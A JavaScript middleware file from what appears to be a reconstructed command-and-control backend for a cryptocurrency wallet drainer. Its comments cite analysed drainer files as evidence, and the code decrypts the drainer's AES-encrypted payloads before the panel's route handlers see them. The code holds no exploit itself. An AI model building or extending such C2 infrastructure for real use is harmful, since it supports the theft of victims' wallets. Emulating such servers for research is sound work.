/**
 * MIDDLEWARE: Decrypt Payload — AES decryption for C2-encrypted requests
 * CONFIRMED — Evidence: c2-channel.js sends { d: encrypted_json },
 *             angel_drainer_decrypt_config.js (CryptoJS.AES).
 * The drainer script encrypts all payloads before sending to C2.
 * This middleware transparently decrypts them before route handlers process req.body.
 */
const { decrypt } = require("../utils/encryption");

function decryptPayload(req, res, next) {
  if (req.method !== "POST" && req.method !== "PUT") return next();

  if (req.body && req.body.d && typeof req.body.d === "string") {
    try {
      const decrypted = decrypt(req.body.d);
      if (decrypted && typeof decrypted === "object") {
        req.body = decrypted;
        req._encrypted = true;
      } else if (typeof decrypted === "string") {
        try {
          req.body = JSON.parse(decrypted);
          req._encrypted = true;
        } catch(e) {
          req.body = { raw: decrypted };
          req._encrypted = true;
        }
      }
    } catch(err) {
      // If decryption fails, pass through unmodified body
      // This allows non-encrypted panel requests to work normally
      req._encrypted = false;
    }
  }

  next();
}

module.exports = decryptPayload;
